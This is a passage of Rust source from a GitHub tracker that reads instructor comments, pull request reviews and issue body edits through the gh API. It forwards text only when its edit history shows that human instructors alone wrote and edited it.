    let edited = |row: &TypedCommentRow| row.updated_at.as_deref() != Some(row.created_at.as_str());
    let edited_ids: Vec<&str> = written
        .iter()
        .filter(|(row, ..)| edited(row))
        .filter_map(|(row, ..)| row.node_id.as_deref())
        .collect();
    let editors = comment_editors(gh, &edited_ids)?;
    let mut comments = Vec::new();
    for (row, author, body) in written {
        let mut edited_at = None;
        if edited(row) {
            let node = row.node_id.as_deref().and_then(|id| editors.get(id));
            if !matches!(check_edits(node, instructors), EditVerdict::Instructors) {
                continue;
            }
            edited_at = node.and_then(|node| node.last_edited_at.clone());
            if let Some(at) = &edited_at {
                require_utc_second(&args, "lastEditedAt", at)?;
            }
        }
        comments.push(InstructorComment {
            author: author.to_owned(),
            written_at: row.created_at.clone(),
            edited_at,
            body: body.to_owned(),
        });
    }
    let Some(oldest) = comments.first() else {
        return Ok(InstructorComments::default());
    };
    let query = issue_query_args(repo, ACTIVITY_QUERY, issue)?;
    let answer: ActivityAnswer = gh_json(gh, &query, "a GraphQL response with the issue")?;
    let found = answer.data.repository.issue;
    if let Some(at) = &found.last_edited_at {
        require_utc_second(&query, "lastEditedAt", at)?;
    }
    let body_edited_at = instructors_body_edit(
        &found.user_content_edits,
        found.last_edited_at.as_deref(),
        found.editor.as_ref(),
        &oldest.written_at,
        instructors,
    );
    Ok(InstructorComments {
        comments,
        body_edited_at,
    })
}

pub(super) fn is_instructor_comment(
    author: &str,
    typename: &str,
    body: &str,
    instructors: &[String],
) -> bool {
    typename == "User"
        && is_instructor(Some(author), instructors)
        && !is_factory_comment(body)
        && !body.trim().is_empty()
}

pub(super) fn instructors_body_edit(
    edits: &EditHistory,
    last_edited_at: Option<&str>,
    editor: Option<&Actor>,
    since: &str,
    instructors: &[String],
) -> Option<String> {
    let at = last_edited_at.filter(|at| *at >= since)?;
    let by_instructors = body_edits_whole_since(edits, last_edited_at, editor, since)
        && is_human_instructor(editor, instructors)
        && edits
            .nodes
            .iter()
            .filter(|edit| edit.edited_at.as_str() >= since)
            .all(|edit| is_human_instructor(edit.editor.as_ref(), instructors));
    by_instructors.then(|| at.to_owned())
}

fn utc_ms(args: &[String], name: &str, value: &str) -> Result<u64, TrackerError> {
    require_utc_second(args, name, value)?;
    value
        .parse::<jiff::Timestamp>()
        .ok()
        .and_then(|at| u64::try_from(at.as_millisecond()).ok())
        .ok_or_else(|| {
            parse_error(
                args,
                &format!("{name} as a time since 1970, got {}", quoted(value)),
            )
        })
}

/// `value`, which `name` names in the message, as a check that it is GitHub's
/// `YYYY-MM-DDTHH:MM:SSZ`, else a parse error of the call with `args`.
fn require_utc_second(args: &[String], name: &str, value: &str) -> Result<(), TrackerError> {
    if is_utc_second(value) {
        Ok(())
    } else {
        Err(parse_error(
            args,
            &format!("{name} as YYYY-MM-DDTHH:MM:SSZ, got {}", quoted(value)),
        ))
    }
}

/// The arguments the GraphQL reads are named by in errors raised before any call.
fn graphql_args() -> Vec<String> {
    vec!["api".to_string(), "graphql".to_string()]
}

/// Whether an edit history can be trusted to show every edit up to the latest one: it is not
/// cut off (a full page, or a total larger than the page, may hide entries) and, when there is
/// a latest edit, the newest entry is that edit by that editor.
fn edits_whole(edits: &EditHistory, last_edited_at: Option<&str>, editor: Option<&Actor>) -> bool {
    !is_cut_off(edits.total_count, edits.nodes.len())
        && newest_is_last_edit(edits, last_edited_at, editor)
}

/// Whether the text of a review, a comment or an inline comment is its instructor's alone: it
/// was never edited, or the person who last edited it and every person in its edit history is a
/// human instructor (the creation is the oldest entry, by the author) and the history is whole.
/// One that GitHub shows no history for, or shows cut off, is not trusted.
fn text_is_instructors(
    last_edited_at: Option<&str>,
    editor: Option<&Actor>,
    edits: Option<&EditHistory>,
    instructors: &[String],
) -> bool {
    if last_edited_at.is_none() {
        return true;
    }
    is_human_instructor(editor, instructors)
        && edits.is_some_and(|edits| {
            edits_whole(edits, last_edited_at, editor)
                && edits
                    .nodes
                    .iter()
                    .all(|edit| is_human_instructor(edit.editor.as_ref(), instructors))
        })
}

/// One comment of the REST listing. `user` is null for a deleted account.
#[derive(serde::Deserialize)]
struct ActivityRow {
    id: u64,
    #[serde(default)]
    node_id: Option<String>,
    #[serde(default)]
    user: Option<RestUser>,
    #[serde(default)]
    created_at: Option<String>,
    #[serde(default)]
    updated_at: Option<String>,
    #[serde(default)]
    body: Option<String>,
}

#[derive(serde::Deserialize)]
struct RestUser {
    login: String,
}

#[derive(serde::Deserialize)]
struct ActivityAnswer {
    data: ActivityData,
}

#[derive(serde::Deserialize)]
struct ActivityData {
    repository: ActivityRepository,
}

#[derive(serde::Deserialize)]
struct ActivityRepository {
    issue: ActivityIssue,
}

/// The issue's body and who edited it last, with the history of its edits.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct ActivityIssue {
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    last_edited_at: Option<String>,
    #[serde(default)]
    editor: Option<Actor>,
    user_content_edits: EditHistory,
}

/// One entry for each id asked for, in no promised order; `null` for a comment that is gone.
#[derive(serde::Deserialize)]
struct CommentEditorsAnswer {
    data: CommentEditorsData,
}

#[derive(serde::Deserialize)]
struct CommentEditorsData {
    nodes: Vec<Option<CommentEditors>>,
}

/// The last editor and the edit history of one comment.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct CommentEditors {
    id: String,
    #[serde(default)]
    last_edited_at: Option<String>,
    #[serde(default)]
    editor: Option<Actor>,
    user_content_edits: EditHistory,
}

/// A GraphQL `fullDatabaseId` is a BigInt that GraphQL sends as a decimal string; a number is
/// read too.
#[derive(serde::Deserialize)]
#[serde(untagged)]
enum DatabaseId {
    Text(String),
    Number(serde_json::Number),
}

/// A comment a review left on a line of the diff. Its edit history is read on its own.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct FeedbackInline {
    #[serde(default)]
    id: Option<String>,
    #[serde(default)]
    full_database_id: Option<DatabaseId>,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    path: Option<String>,
    #[serde(default)]
    line: Option<u64>,
    #[serde(default)]
    original_line: Option<u64>,
    #[serde(default)]
    author: Option<Actor>,
    #[serde(default)]
    last_edited_at: Option<String>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct FeedbackInlineComments {
    #[serde(default)]
    total_count: Option<u64>,
    nodes: Vec<FeedbackInline>,
}

/// `submitted_at` is null for a review still pending; the author and editor for a deleted
/// account.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct FeedbackReview {
    #[serde(default)]
    full_database_id: Option<DatabaseId>,
    state: String,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    submitted_at: Option<String>,
    #[serde(default)]
    author: Option<Actor>,
    #[serde(default)]
    last_edited_at: Option<String>,
    #[serde(default)]
    editor: Option<Actor>,
    #[serde(default)]
    user_content_edits: Option<EditHistory>,
    comments: FeedbackInlineComments,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct PageInfo {
    #[serde(default)]
    start_cursor: Option<String>,
}

/// A page of reviews or conversation comments, oldest first, with GitHub's count of all of them
/// and the cursor of its first node.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct Page<N> {
    #[serde(default)]
    total_count: Option<u64>,
    #[serde(default)]
    page_info: Option<PageInfo>,
    nodes: Vec<N>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct FeedbackPrComment {
    #[serde(default)]
    full_database_id: Option<DatabaseId>,
    #[serde(default)]
    body: Option<String>,
    created_at: String,
    #[serde(default)]
    author: Option<Actor>,
    #[serde(default)]
    last_edited_at: Option<String>,
    #[serde(default)]
    editor: Option<Actor>,
    #[serde(default)]
    user_content_edits: Option<EditHistory>,
}

#[derive(serde::Deserialize)]
struct FeedbackPull {
    reviews: Page<FeedbackReview>,
    comments: Page<FeedbackPrComment>,
}

#[derive(serde::Deserialize)]
struct FeedbackAnswer {
    data: FeedbackData,
}

#[derive(serde::Deserialize)]
struct FeedbackData {
    repository: FeedbackRepository,
}

/// `pullRequest` is null when the pull request is gone.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct FeedbackRepository {
    #[serde(default)]
    pull_request: Option<FeedbackPull>,
}

/// The answer to a paging query: one page of the list it asks for.
#[derive(serde::Deserialize)]
struct BeforeAnswer<N> {
    data: BeforeData<N>,
}

#[derive(serde::Deserialize)]
struct BeforeData<N> {
    repository: BeforeRepository<N>,
}

/// `pullRequest` is null when the pull request is gone.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct BeforeRepository<N> {
    pull_request: Option<BeforePull<N>>,
}

/// The one list a paging query asks for, under GitHub's name for it.
#[derive(serde::Deserialize)]
struct BeforePull<N> {
    #[serde(alias = "reviews", alias = "comments")]
    page: Page<N>,
}

/// A list of a pull request that [`pr_feedback`] pages back through.
struct PagedList<N> {
    /// What the list holds, for error text.
    name: &'static str,
    /// What a node's time is called, for error text.
    time_name: &'static str,
    /// When a node was written or submitted; `None` for a review still pending.
    time: fn(&N) -> Option<&str>,
    /// The query for the page before a cursor.
    before_query: &'static str,
    /// How many nodes one page holds.
    page_size: usize,
    /// The most pages one read takes.
    page_limit: usize,
}

const REVIEWS: PagedList<FeedbackReview> = PagedList {
    name: "reviews",
    time_name: "a review time",
    time: review_time,
    before_query: REVIEWS_BEFORE_QUERY,
    page_size: 50,
    page_limit: REVIEW_PAGE_LIMIT,
};

const CONVERSATION_COMMENTS: PagedList<FeedbackPrComment> = PagedList {
    name: "conversation comments",
    time_name: "a comment time",
    time: comment_time,
    before_query: COMMENTS_BEFORE_QUERY,
    page_size: 100,
    page_limit: COMMENT_PAGE_LIMIT,
};

fn review_time(review: &FeedbackReview) -> Option<&str> {
    review.submitted_at.as_deref()
}

fn comment_time(comment: &FeedbackPrComment) -> Option<&str> {
    Some(&comment.created_at)
}

/// The review states whose inline comments are read: every submitted one.
const FEEDBACK_STATES: [&str; 4] = ["CHANGES_REQUESTED", "COMMENTED", "APPROVED", "DISMISSED"];

fn database_id(id: Option<&DatabaseId>) -> Option<u64> {
    match id? {
        // A JSON number is read only as a whole number JavaScript also holds exactly.
        DatabaseId::Number(number) => number.as_u64().filter(|id| *id < (1 << 53)),
        DatabaseId::Text(text) => digits(text),
    }
}

/// An instructor's comment made during a build.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Comment {
    pub id: String,
    pub author: String,
    pub created_at: String,
    pub body: String,
}

/// An instructor's edit of the issue body: when, by whom, and the whole body as it stands now.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct BodyEdit {
    pub edited_at: String,
    pub editor: String,
    pub body: String,
}

/// Why an instructor's comment was not forwarded.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DropReason {
    EditedByOther,
    Unverifiable,
}

/// An instructor's comment that was not forwarded because its text may not be the
/// instructor's.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Dropped {
    pub id: String,
    pub reason: DropReason,
}

/// What the instructors did on an issue since a moment.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Activity {
    /// Oldest first.
    pub comments: Vec<Comment>,
    pub body_edit: Option<BodyEdit>,
    pub dropped: Vec<Dropped>,
}

/// Where a piece of feedback was written. `state` is GitHub's review state.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum FeedbackKind {
    Review { state: String },
    PrComment,
    IssueComment,
    IssueBody,
}

/// A comment a review left on a line of the pull request's diff.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct InlineComment {
    pub id: Option<u64>,
    pub path: String,
    /// The line it is on, or was on when the diff changed; `None` when GitHub gives neither.
    pub line: Option<u64>,
    pub body: String,
}

/// One piece of instructor feedback: a review of a pull request, or a comment on it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Feedback {
    /// `review:<id>`, `pr-comment:<id>`, `issue-comment:<id>` or `issue-body:<edited at>`, so the
    /// id spaces cannot collide.
    pub id: String,
    pub author: String,
    pub kind: FeedbackKind,
    /// GitHub's UTC form, e.g. `2026-10-04T10:13:16Z`.
    pub created_at: String,
    /// The review's body or the comment's text; empty when there is none.
    pub body: String,
    /// The comments a review left on lines of the diff, in GitHub's order; empty for any other
    /// kind.
    pub inline: Vec<InlineComment>,
    /// How many inline comments of a review were not read; 0 for any other kind.
    pub inline_unread: u64,
}

/// Whether an instructor or one of the App bots `bots` applied the `factory:ready` label in
/// force, and every edit and rename since was an instructor's or a bot's.
pub fn approval<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    instructors: &[String],
    bots: &[String],
) -> Result<Approval, TrackerError> {
    let found = read_history(gh, repo, issue)?;
    Ok(judge_approval(
        &found,
        State::Ready.label(),
        instructors,
        bots,
    ))
}

/// The approval a takeover's claim was made on: [`judge_claimed_approval`] over one read of
/// the issue's history, its timestamps checked.
pub fn claimed_approval<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    identity: &FactoryIdentity,
    instructors: &[String],
) -> Result<Approval, TrackerError> {
    let found = read_history(gh, repo, issue)?;
    Ok(judge_claimed_approval(
        &found,
        State::Ready.label(),
        identity,
        instructors,
    ))
}

/// Whether the issue text is as an instructor left it at `since`: edited and renamed since by
/// instructors and the App bots `bots` alone.
pub fn text_check<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    since: &str,
    instructors: &[String],
    bots: &[String],
) -> Result<TextCheck, TrackerError> {
    require_utc_second(&graphql_args(), "`since`", since)?;
    let found = read_history(gh, repo, issue)?;
    Ok(text_changes_since(
        &found,
        since,
        instructors,
        bots,
        timeline_reaches(&found, since),
    ))
}

/// Whether anyone edited the body or renamed the title at or after `since`.
pub fn text_edited_since<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    since: &str,
) -> Result<bool, TrackerError> {
    require_utc_second(&graphql_args(), "`since`", since)?;
    Ok(edited_since(&read_history(gh, repo, issue)?, since))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct MergedPull {
    pub number: u64,
    pub merged_at: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum MergedHold {
    Clear,
    Held(MergedPull),
    EditsCut(MergedPull),
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BodyHistory {
    #[serde(default)]
    pub last_edited_at: Option<String>,
    #[serde(default)]
    pub editor: Option<Actor>,
    pub user_content_edits: EditHistory,
}

pub fn judge_merged_hold(
    merges: impl IntoIterator<Item = MergedPull>,
    body: &BodyHistory,
    instructors: &[String],
) -> MergedHold {
    let newest = merges
        .into_iter()
        .max_by(|a, b| (&a.merged_at, a.number).cmp(&(&b.merged_at, b.number)));
    let Some(newest) = newest else {
        return MergedHold::Clear;
    };
    let whole = body_edits_whole_since(
        &body.user_content_edits,
        body.last_edited_at.as_deref(),
        body.editor.as_ref(),
        &newest.merged_at,
    );
    if !whole {
        return MergedHold::EditsCut(newest);
    }
    let lifted = body.user_content_edits.nodes.iter().any(|edit| {
        edit.edited_at > newest.merged_at && is_human_instructor(edit.editor.as_ref(), instructors)
    });
    if lifted {
        MergedHold::Clear
    } else {
        MergedHold::Held(newest)
    }
}

#[derive(serde::Deserialize)]
struct MergesAnswer {
    data: MergesData,
}

#[derive(serde::Deserialize)]
struct MergesData {
    repository: MergesRepository,
}

#[derive(serde::Deserialize)]
struct MergesRepository {
    issue: BodyHistory,
    #[serde(flatten)]
    found: BTreeMap<String, MergesFound>,
}

#[derive(serde::Deserialize)]
#[serde(untagged)]
enum MergesFound {
    #[serde(rename_all = "camelCase")]
    OnBranch {
        total_count: u64,
        nodes: Vec<MergeOnBranch>,
    },
    #[serde(rename_all = "camelCase")]
    Pull {
        number: u64,
        state: String,
        merged_at: Option<String>,
    },
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct MergeOnBranch {
    number: u64,
    merged_at: Option<String>,
    is_cross_repository: bool,
}

fn merges_query(prs: &BTreeSet<u64>, branches: usize) -> String {
    let variables: String = (0..branches).map(|n| format!(", $b{n}: String!")).collect();
    let pulls: String = prs
        .iter()
        .map(|pr| format!(" p{pr}: pullRequest(number: {pr}) {{ number state mergedAt }}"))
        .collect();
    let on_branches: String = (0..branches)
        .map(|n| {
            format!(
                " b{n}: pullRequests(headRefName: $b{n}, states: [MERGED], first: {HISTORY_PAGE}) {{ totalCount nodes {{ number mergedAt isCrossRepository }} }}"
            )
        })
        .collect();
    format!(
        "query($owner: String!, $name: String!, $number: Int!{variables}) {{ repository(owner: $owner, name: $name) {{ issue(number: $number) {{ lastEditedAt editor {{ __typename login }} userContentEdits(first: {HISTORY_PAGE}) {{ totalCount nodes {{ editedAt editor {{ __typename login }} }} }} }}{pulls}{on_branches} }} }}"
    )
}

pub fn merged_hold<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    prs: &BTreeSet<u64>,
    branches: &BTreeSet<String>,
    instructors: &[String],
) -> Result<MergedHold, TrackerError> {
    if prs.is_empty() && branches.is_empty() {
        return Ok(MergedHold::Clear);
    }
    let expected = "a GraphQL response with the issue's edits and every pull request asked for";
    let mut args = issue_query_args(repo, &merges_query(prs, branches.len()), issue)?;
    for (n, branch) in branches.iter().enumerate() {
        args.extend(["-f".to_string(), format!("b{n}={branch}")]);
    }
    let answer: MergesAnswer = gh_json(gh, &args, expected)?;
    let MergesRepository {
        issue: body,
        mut found,
    } = answer.data.repository;
    let unreadable = || parse_error(&args, expected);
    let merged = |number: u64, merged_at: Option<String>| {
        let merged_at = merged_at.ok_or_else(unreadable)?;
        require_utc_second(&args, "a merge time", &merged_at)?;
        Ok::<_, TrackerError>(MergedPull { number, merged_at })
    };
    let mut merges = Vec::new();
    for pr in prs {
        match found.remove(&format!("p{pr}")) {
            Some(MergesFound::Pull {
                number,
                state,
                merged_at,
            }) if number == *pr => match state.as_str() {
                "MERGED" => merges.push(merged(number, merged_at)?),
                "OPEN" | "CLOSED" => {}
                _ => return Err(unreadable()),
            },
            _ => return Err(unreadable()),
        }
    }
    for n in 0..branches.len() {
        match found.remove(&format!("b{n}")) {
            Some(MergesFound::OnBranch { total_count, nodes })
                if total_count == nodes.len() as u64 =>
            {
                for pull in nodes.into_iter().filter(|pull| !pull.is_cross_repository) {
                    merges.push(merged(pull.number, pull.merged_at)?);
                }
            }
            _ => return Err(unreadable()),
        }
    }
    let times = body
        .user_content_edits
        .nodes
        .iter()
        .map(|edit| edit.edited_at.as_str())
        .chain(body.last_edited_at.as_deref());
    for at in times {
        require_utc_second(&args, "an edit time", at)?;
    }
    Ok(judge_merged_hold(merges, &body, instructors))
}

/// What the instructors wrote on the issue after `since`.
pub fn activity_since<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    since: &str,
    instructors: &[String],
) -> Result<Activity, TrackerError> {
    let comments_path = format!("repos/{repo}/issues/{issue}/comments");
    let query = issue_query_args(repo, ACTIVITY_QUERY, issue)?;
    require_utc_second(
        &["api".to_string(), comments_path.clone()],
        "`since`",
        since,
    )?;
    let listed: Vec<ActivityRow> = gh_pages(
        gh,
        &[
            "api".to_string(),
            format!("{comments_path}?since={since}&per_page=100"),
            "--paginate".to_string(),
        ],
        "JSON arrays of comments",
    )?;
    let mut written: Vec<&ActivityRow> = listed
        .iter()
        .filter(|c| c.created_at.as_deref().is_some_and(|at| at > since))
        .filter(|c| is_instructor(c.user.as_ref().map(|u| u.login.as_str()), instructors))
        .filter(|c| !is_factory_comment(c.body.as_deref().unwrap_or_default()))
        .collect();
    // Stable, so comments of the same second keep the order they were read in.
    written.sort_by(|a, b| a.created_at.cmp(&b.created_at));
    let edited = |c: &ActivityRow| c.updated_at != c.created_at;
    // Who edited the edited ones, in one call for each 100 of them.
    let edited_ids: Vec<&str> = written
        .iter()
        .filter(|c| edited(c))
        .filter_map(|c| c.node_id.as_deref())
        .collect();
    let editors = comment_editors(gh, &edited_ids)?;
    let mut comments = Vec::new();
    let mut dropped = Vec::new();
    for c in written {
        if edited(c) {
            let node = c.node_id.as_deref().and_then(|id| editors.get(id));
            let reason = match check_edits(node, instructors) {
                EditVerdict::Instructors => None,
                EditVerdict::Other => Some(DropReason::EditedByOther),
                EditVerdict::Unverifiable => Some(DropReason::Unverifiable),
                // Not forwardable and not reported: there is nothing to point a notice at.
                EditVerdict::Gone => continue,
            };
            if let Some(reason) = reason {
                dropped.push(Dropped {
                    id: c.id.to_string(),
                    reason,
                });
                continue;
            }
        }
        comments.push(Comment {
            id: c.id.to_string(),
            author: c.user.as_ref().map(|u| u.login.clone()).unwrap_or_default(),
            created_at: c.created_at.clone().unwrap_or_default(),
            body: c.body.clone().unwrap_or_default(),
        });
    }

    let answer: ActivityAnswer = gh_json(gh, &query, "a GraphQL response with the issue")?;
    let found = answer.data.repository.issue;
    // The history comes newest first, so a page that is full or short of the total may be
    // missing the latest edits, and a newest entry that is not the latest edit means the same:
    // fail closed. The creation entry is before `since` for an issue that existed before the
    // run.
    let only_instructors = edits_whole(
        &found.user_content_edits,
        found.last_edited_at.as_deref(),
        found.editor.as_ref(),
    ) && found
        .user_content_edits
        .nodes
        .iter()
        // The same second counts as after, as in `text_changes_since`: a stranger's edit in the
        // second of `since` may have come after the last read.
        .filter(|edit| edit.edited_at.as_str() >= since)
        .all(|edit| is_human_instructor(edit.editor.as_ref(), instructors));
    let body_edit = match (&found.last_edited_at, &found.editor) {
        (Some(edited_at), Some(editor))
            if only_instructors
                && edited_at.as_str() > since
                && is_human_instructor(Some(editor), instructors) =>
        {
            Some(BodyEdit {
                edited_at: edited_at.clone(),
                editor: editor.login.clone(),
                body: found.body.clone().unwrap_or_default(),
            })
        }
        _ => None,
    };
    Ok(Activity {
        comments,
        body_edit,
        dropped,
    })
}

/// How far an edited comment can be trusted, from its entry in [`comment_editors`].
enum EditVerdict {
    Instructors,
    Other,
    Unverifiable,
    Gone,
}

/// Whether a comment updated after it was written may be trusted: GitHub has no edit of it, or
/// every edit is by an instructor who is a `User`. There is no `since` cut-off: any other editor
/// at any time makes it `Other`, even with a too-long history; a history that may hide more is
/// `Unverifiable`, no entry `Gone`.
fn check_edits(node: Option<&CommentEditors>, instructors: &[String]) -> EditVerdict {
    let Some(node) = node else {
        return EditVerdict::Gone;
    };
    let last_other =
        node.last_edited_at.is_some() && !is_human_instructor(node.editor.as_ref(), instructors);
    // Every entry, the creation included (its editor is the author, an instructor).
    let any_other = node
        .user_content_edits
        .nodes
        .iter()
        .any(|edit| !is_human_instructor(edit.editor.as_ref(), instructors));
    if last_other || any_other {
        EditVerdict::Other
    } else if edits_whole(
        &node.user_content_edits,
        node.last_edited_at.as_deref(),
        node.editor.as_ref(),
    ) {
        EditVerdict::Instructors
    } else {
        EditVerdict::Unverifiable
    }
}

/// The last editor and the last 100 edits of the comments with these node ids, by id: one call
/// for each 100 ids, and none for no ids. A comment that is gone is not in the map. A call that
/// fails fails the read.
fn comment_editors<G: Gh + ?Sized>(
    gh: &G,
    ids: &[&str],
) -> Result<HashMap<String, CommentEditors>, TrackerError> {
    let mut found = HashMap::new();
    for chunk in ids.chunks(COMMENT_EDITOR_IDS) {
        let mut args = vec![
            "api".to_string(),
            "graphql".to_string(),
            "-f".to_string(),
            format!("query={COMMENT_EDITOR_QUERY}"),
        ];
        for id in chunk {
            args.push("-f".to_string());
            args.push(format!("ids[]={id}"));
        }
        let answer: CommentEditorsAnswer =
            gh_json(gh, &args, "a GraphQL response with the comments")?;
        for node in answer.data.nodes.into_iter().flatten() {
            found.insert(node.id.clone(), node);
        }
    }
    Ok(found)
}

/// The instructors' feedback on pull request `pr` after `since`, reading back no further than
/// `floor`.
pub fn pr_feedback<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
    since: &str,
    floor: &str,
    instructors: &[String],
) -> Result<Vec<Feedback>, TrackerError> {
    for (name, time) in [("since", since), ("floor", floor)] {
        require_utc_second(&graphql_args(), &format!("`{name}`"), time)?;
    }
    let args = issue_query_args(repo, PR_FEEDBACK_QUERY, pr)?;
    let answer: FeedbackAnswer = gh_json(gh, &args, "a GraphQL response with the pull request")?;
    let Some(pull) = answer.data.repository.pull_request else {
        return Ok(Vec::new());
    };
    let unreadable =
        |what: &str, got: &str| parse_error(&args, &format!("{what}, got {}", quoted(got)));
    // Written by an instructor who is a person, and not by the factory.
    let theirs = |author: Option<&Actor>, body: Option<&str>| {
        is_human_instructor(author, instructors) && !is_factory_comment(body.unwrap_or_default())
    };

    let reviews = page_back(gh, repo, pr, floor, &args, pull.reviews, &REVIEWS)?;
    let comments = page_back(
        gh,
        repo,
        pr,
        floor,
        &args,
        pull.comments,
        &CONVERSATION_COMMENTS,
    )?;
    // The reviews to judge, with the time each was submitted.
    let mut judged: Vec<(FeedbackReview, String)> = Vec::new();
    for review in reviews {
        if !theirs(review.author.as_ref(), review.body.as_deref())
            || !text_is_instructors(
                review.last_edited_at.as_deref(),
                review.editor.as_ref(),
                review.user_content_edits.as_ref(),
                instructors,
            )
        {
            continue;
        }
        let Some(at) = review.submitted_at.clone() else {
            continue;
        };
        require_utc_second(&args, "a review time", &at)?;
        if at.as_str() <= since {
            continue;
        }
        judged.push((review, at));
    }

    // The edit history of every edited inline comment of those reviews, read together.
    let mut edited_ids: Vec<&str> = Vec::new();
    let mut seen: HashSet<&str> = HashSet::new();
    for (review, _) in &judged {
        if !FEEDBACK_STATES.contains(&review.state.as_str()) {
            continue;
        }
        for c in &review.comments.nodes {
            if let Some(id) = c.id.as_deref()
                && c.last_edited_at.is_some()
                && theirs(c.author.as_ref(), c.body.as_deref())
                && seen.insert(id)
            {
                edited_ids.push(id);
            }
        }
    }
    let histories = comment_editors(gh, &edited_ids)?;

    let mut found: Vec<Feedback> = Vec::new();
    for (review, at) in &judged {
        let body = review.body.clone().unwrap_or_default();
        let inline_unread = review
            .comments
            .total_count
            .unwrap_or(0)
            .saturating_sub(review.comments.nodes.len() as u64);
        let mut inline = Vec::new();
        for c in &review.comments.nodes {
            if !theirs(c.author.as_ref(), c.body.as_deref()) {
                continue;
            }
            // One that was never edited needs no history; an edited one with no node id, or
            // whose history the answer does not have (it is gone), is not trusted.
            if c.last_edited_at.is_some() {
                let node = c.id.as_deref().and_then(|id| histories.get(id));
                let trusted = node.is_some_and(|node| {
                    text_is_instructors(
                        node.last_edited_at.as_deref(),
                        node.editor.as_ref(),
                        Some(&node.user_content_edits),
                        instructors,
                    )
                });
                if !trusted {
                    continue;
                }
            }
            inline.push(InlineComment {
                id: database_id(c.full_database_id.as_ref()),
                path: c.path.clone().unwrap_or_default(),
                line: c.line.or(c.original_line),
                body: c.body.clone().unwrap_or_default(),
            });
        }
        // An approval's body is not read, so "LGTM!" does not send the pull request back to
        // draft. A comment and a `COMMENTED` review always count: the factory's login opens
        // the pull requests, so an instructor acting as it cannot approve or request changes
        // and comments are its only way to ask.
        let counts = match review.state.as_str() {
            "CHANGES_REQUESTED" | "COMMENTED" => true,
            "APPROVED" => !inline.is_empty(),
            "DISMISSED" => !body.trim().is_empty() || !inline.is_empty(),
            _ => false,
        };
        if !counts {
            continue;
        }
        let Some(id) = database_id(review.full_database_id.as_ref()) else {
            return Err(unreadable("a review with an id", &review.state));
        };
        found.push(Feedback {
            id: format!("review:{id}"),
            author: review
                .author
                .as_ref()
                .map(|a| a.login.clone())
                .unwrap_or_default(),
            kind: FeedbackKind::Review {
                state: review.state.clone(),
            },
            created_at: at.clone(),
            body,
            inline,
            inline_unread,
        });
    }

    for comment in &comments {
        if !theirs(comment.author.as_ref(), comment.body.as_deref())
            || !text_is_instructors(
                comment.last_edited_at.as_deref(),
                comment.editor.as_ref(),
                comment.user_content_edits.as_ref(),
                instructors,
            )
        {
            continue;
        }
        require_utc_second(&args, "a comment time", &comment.created_at)?;
        if comment.created_at.as_str() <= since {
            continue;
        }
        let Some(id) = database_id(comment.full_database_id.as_ref()) else {
            return Err(unreadable("a comment with an id", &comment.created_at));
        };
        found.push(Feedback {
            id: format!("pr-comment:{id}"),
            author: comment
                .author
                .as_ref()
                .map(|a| a.login.clone())
                .unwrap_or_default(),
            kind: FeedbackKind::PrComment,
            created_at: comment.created_at.clone(),
            body: comment.body.clone().unwrap_or_default(),
            inline: Vec::new(),
            inline_unread: 0,
        });
    }
    // Stable, so a review and a comment of the same second keep the order they were read in.
    found.sort_by(|a, b| a.created_at.cmp(&b.created_at));
    Ok(found)
}

/// Every node of `list` on pull request `pr` that may be new, oldest first: the newest page
/// `first` and the pages before it, read with `before:` until one starts at or before `floor` or
/// is empty. A repeated cursor, a page past the list's limit, a missing cursor or a vanished
/// pull request is an error (`args` names the call): a read short of `floor` must not pass as
/// empty.
fn page_back<G, N>(
    gh: &G,
    repo: &str,
    pr: u64,
    floor: &str,
    args: &[String],
    first: Page<N>,
    list: &PagedList<N>,
) -> Result<Vec<N>, TrackerError>
where
    G: Gh + ?Sized,
    N: DeserializeOwned,
{
    let name = list.name;
    let total = first.total_count.unwrap_or(0);
    let mut cursor = first.page_info.and_then(|info| info.start_cursor);
    let mut nodes = first.nodes;
    let mut pages = 1;
    while total > nodes.len() as u64 {
        // The oldest node read is proven old only by a time at or before `floor`.
        if let Some(at) = nodes.first().and_then(list.time) {
            require_utc_second(args, list.time_name, at)?;
            if at <= floor {
                break;
            }
        }
        let Some(before) = cursor.take() else {
            return Err(parse_error(
                args,
                &format!(
                    "a cursor for the {name} before the oldest one read, since there are {total} and {} were read",
                    nodes.len()
                ),
            ));
        };
        if pages >= list.page_limit {
            return Err(parse_error(
                args,
                &format!(
                    "the {name} since {floor} within {} pages of {}",
                    list.page_limit, list.page_size
                ),
            ));
        }
